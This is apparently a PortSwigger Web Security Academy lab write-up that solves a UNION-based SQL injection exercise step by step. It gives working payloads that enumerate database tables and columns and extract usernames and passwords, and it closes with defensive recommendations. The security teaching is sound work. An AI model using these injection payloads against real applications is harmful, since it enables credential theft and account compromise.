# Lab 05: SQL Injection Attack — Listing Database Contents on Non-Oracle Databases

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Difficulty | Practitioner |
| Vulnerability | SQL Injection |
| Attack technique | UNION-based SQL Injection |
| Database identification | PostgreSQL-compatible syntax (inferred from observed behaviour) |
| Status | Solved |
| Repository | `portswigger-sql-injection` |

**Official lab:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle

---

## 1. Objective

The objective was to exploit a SQL injection vulnerability in the product category filter to:

- Enumerate database tables.
- Identify the table containing user credentials.
- Enumerate the columns within that table.
- Retrieve usernames and passwords.
- Log in as the administrator to complete the lab.

## 2. Vulnerability Concept

UNION-based SQL injection allows an attacker to append another SELECT query to an application's original SQL query.

When the application displays the results of the injected query, an attacker may be able to retrieve information from other database tables.

The UNION operator requires the combined queries to return compatible result sets, including the same number of columns and compatible data types.

## 3. Initial Observation

The vulnerable parameter was:

`category`

The original request used the product category filter:

```http
GET /filter?category=Tech+gifts HTTP/2
```

The baseline request returned:

- HTTP status: `200 OK`
- Four products.
- The lab remained unsolved.

The category parameter was selected as the injection point.

## 4. Methodology and Exploitation

### Step 1: Determine the number of columns

The number of columns in the original SQL query must be established before constructing a successful UNION query.

I used ORDER BY testing and confirmed that the original query returned **two columns**.

This established the column count required for subsequent UNION queries.

### Step 2: Identify the database comment syntax

My initial attempts using the `#` comment character returned HTTP 500 errors.

I replaced `#` with `--`, after which the UNION query returned HTTP 200.

Successful test payload:

```sql
Tech gifts' UNION SELECT NULL,NULL FROM information_schema.tables--
```

This demonstrated that the alternative comment syntax worked in the lab.

The observed behaviour was consistent with PostgreSQL-style SQL syntax. However, the comment test alone does not conclusively identify the database engine.

### Step 3: Enumerate database tables

I queried the `information_schema.tables` metadata view to retrieve table names.

Payload:

```sql
Tech gifts' UNION SELECT table_name,NULL FROM information_schema.tables--
```

URL-encoded payload:

```text
Tech+gifts%27+UNION+SELECT+table_name%2CNULL+FROM+information_schema.tables--
```

The response returned database table names, including:

- `pg_partitioned_table`
- `pg_available_extension_versions`
- `pg_database`
- `pg_class`
- `pg_namespace`
- `pg_stat_activity`
- `users_duayep`

The table `users_duayep` was identified as the application table to investigate for user credentials.

### Step 4: Enumerate columns in the users table

After identifying the table, I queried `information_schema.columns` to retrieve its column names.

Payload:

```sql
Tech gifts' UNION SELECT column_name,NULL
FROM information_schema.columns
WHERE table_name='users_duayep'--
```

URL-encoded payload:

```text
Tech+gifts%27+UNION+SELECT+column_name%2CNULL+FROM+information_schema.columns+WHERE+table_name%3D%27users_duayep%27--
```

The HTTP response returned these three columns:

| Column name | Purpose |
|---|---|
| `username_vbztjt` | Username |
| `email` | Email address |
| `password_bjlqip` | Password |

The unusual suffixes were important. I used the exact column names returned by the database rather than assuming conventional names.

### Step 5: Retrieve usernames and passwords

With the table name and relevant column names identified, I constructed the final UNION query.

Payload:

```sql
Tech gifts' UNION SELECT username_vbztjt,password_bjlqip
FROM users_duayep--
```

URL-encoded payload:

```text
Tech+gifts%27+UNION+SELECT+username_vbztjt%2Cpassword_bjlqip+FROM+users_duayep--
```

The application returned the username and password records through its product listing response.

I identified the administrator credentials and used them to authenticate through the application's login page.

## 5. Evidence and Verification

The following evidence was observed during testing:

| Test | Result |
|---|---|
| Baseline category request | HTTP 200 |
| Initial attempts using `#` | HTTP 500 |
| UNION query using `--` | HTTP 200 |
| Database table enumeration | Successful |
| Users table identification | `users_duayep` |
| Column enumeration | Successful |
| Credential extraction | Successful |
| Administrator authentication | Successful |
| Final lab status | Congratulations, you solved the lab! |

The final PortSwigger lab banner confirmed successful completion.

Sensitive session information and extracted credentials are intentionally excluded from this public write-up.

## 6. Lessons Learned

1. **Determine the column count first:** UNION queries must return the same number of columns as the original query.

2. **Understand database-specific syntax:** Different database engines support different SQL syntax. A comment character that works in one database may fail in another.

3. **Use database metadata:** `information_schema.tables` and `information_schema.columns` provide useful information about database structure.

4. **Avoid assuming table and column names:** Database identifiers may contain randomly generated suffixes.

5. **Follow a logical enumeration process:** Identify the injection point, establish the column count, enumerate tables, enumerate columns, and then retrieve the required records.

6. **Verify exploitation:** A successful HTTP response does not automatically mean a lab is solved. The final lab status must confirm completion.

## 7. Security Impact

An exploitable SQL injection vulnerability can expose sensitive database information, including:

- Usernames and email addresses.
- Password records.
- Application database structure.
- Other confidential business or customer information.

Depending on the application's architecture and database permissions, the impact may extend beyond data disclosure to account compromise or unauthorised modification of records.

## 8. Defensive Recommendations

Developers should:

- Use parameterised queries and prepared statements.
- Avoid constructing SQL queries through unsafe string concatenation.
- Apply least-privilege database permissions.
- Restrict unnecessary access to database metadata.
- Avoid exposing raw database errors to users.
- Store passwords using strong, salted password hashing algorithms.
- Conduct regular security testing and code reviews.

## 9. References

1. PortSwigger Web Security Academy — [SQL Injection: Listing Database Contents on Non-Oracle Databases](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)
2. PortSwigger — [Examining the Database in SQL Injection Attacks](https://portswigger.net/web-security/sql-injection/examining-the-database)
3. PortSwigger — [SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

---

**Final Status: SOLVED**

This lab demonstrated how UNION-based SQL injection can be used to enumerate database metadata and retrieve sensitive application records.
